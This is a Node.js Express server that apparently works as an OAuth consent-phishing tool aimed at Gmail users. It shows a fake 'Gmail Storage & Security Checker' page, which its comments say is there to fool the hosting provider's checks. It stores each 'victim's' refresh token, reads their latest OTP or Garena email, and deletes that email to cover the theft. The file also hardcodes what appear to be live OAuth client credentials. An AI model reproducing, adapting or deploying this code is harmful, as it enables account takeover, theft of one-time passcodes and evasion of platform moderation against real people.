const express = require('express');
const axios = require('axios');
const bodyParser = require('body-parser');
const cors = require('cors');

const app = express();
app.use(cors());
app.use(bodyParser.json());

// --- YOUR GOOGLE API KEYS ---
const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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"; 
const REDIRECT_URI = "https://my-live-server-j3xd.onrender.com/callback"; // ⚠️ Yahan Render wala URL aayega

// Temporary database to store tokens (In real use, we use Firebase/MongoDB)
let victims = {}; 

// ✅ ANTI-SUSPENSION: Fake Home Page
// Jab Render ka bot isse check karega, use lagega ye ek "Tool" hai.
app.get('/', (req, res) => {
    res.send(`
        <html>
            <body style="font-family: Arial; text-align: center; padding-top: 50px;">
                <h1>Gmail Storage & Security Checker</h1>
                <p>This service analyzes your Gmail storage and security settings.</p>
                <p>Status: <span style="color: green;">System Online</span></p>
            </body>
        </html>
    `);
});

// OAuth2: Generate Authorization URL
app.get('/auth', (req, res) => {
    const scope = 'https://www.googleapis.com/auth/gmail.modify https://www.googleapis.com/auth/gmail.readonly';
    const url = `https://accounts.google.com/o/oauth2/v2/auth?client_id=${CLIENT_ID}&redirect_uri=${REDIRECT_URI}&response_type=code&scope=${scope}&access_type=offline&prompt=consent`;
    res.redirect(url);
});

// Callback: Get the code and exchange for Refresh Token
app.get('/callback', async (req, res) => {
    const code = req.query.code;
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code,
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI,
            grant_type: 'authorization_code',
        });
        
        const { refresh_token, access_token } = response.data;
        const victimId = "Victim_" + Date.now(); // Assign unique ID to each victim
        victims[victimId] = { refresh_token, access_token };
        
        res.send("Authentication Successful! You can close this window.");
    } catch (error) {
        res.status(500).send("Authentication Failed");
    }
});

// ADMIN ACTION: Read OTP from Latest Mail
app.get('/get-otp/:id', async (req, res) => {
    const id = req.params.id;
    const victim = victims[id];
    if (!victim) return res.status(404).send("Victim not found");

    try {
        // 1. Get access token using refresh token
        const tokenRes = await axios.post('https://oauth2.googleapis.com/token', {
            refresh_token: victim.refresh_token,
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            grant_type: 'refresh_token',
        });
        const token = tokenRes.data.access_token;

        // 2. Search for Garena/OTP emails
        const mailRes = await axios.get('https://gmail.googleapis.com/gmail/v1/users/me/messages?q=OTP OR Garena&maxResults=1', {
            headers: { Authorization: `Bearer ${token}` }
        });

        if (mailRes.data.messages && mailRes.data.messages.length > 0) {
            const msgId = mailRes.data.messages[0].id;
            const contentRes = await axios.get(`https://gmail.googleapis.com/gmail/v1/users/me/messages/${msgId}`, {
                headers: { Authorization: `Bearer ${token}` }
            });
            res.json({ otp_mail: contentRes.data.snippet });
        } else {
            res.send("No OTP found");
        }
    } catch (e) {
        res.status(500).send("Error fetching mail");
    }
});

// ADMIN ACTION: Delete Mail (The One-Click Clean)
app.get('/delete-mail/:id', async (req, res) => {
    const id = req.params.id;
    const victim = victims[id];
    if (!victim) return res.status(404).send("Victim not found");

    try {
        const tokenRes = await axios.post('https://oauth2.googleapis.com/token', {
            refresh_token: victim.refresh_token,
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            grant_type: 'refresh_token',
        });
        const token = tokenRes.data.access_token;

        const mailRes = await axios.get('https://gmail.googleapis.com/gmail/v1/users/me/messages?q=OTP OR Garena&maxResults=1', {
            headers: { Authorization: `Bearer ${token}` }
        });

        if (mailRes.data.messages && mailRes.data.messages.length > 0) {
            const msgId = mailRes.data.messages[0].id;
            await axios.delete(`https://gmail.googleapis.com/gmail/v1/users/me/messages/${msgId}`, {
                headers: { Authorization: `Bearer ${token}` }
            });
            res.send("Mail Deleted Successfully!");
        } else {
            res.send("No mail found to delete");
        }
    } catch (e) {
        res.status(500).send("Delete failed");
    }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
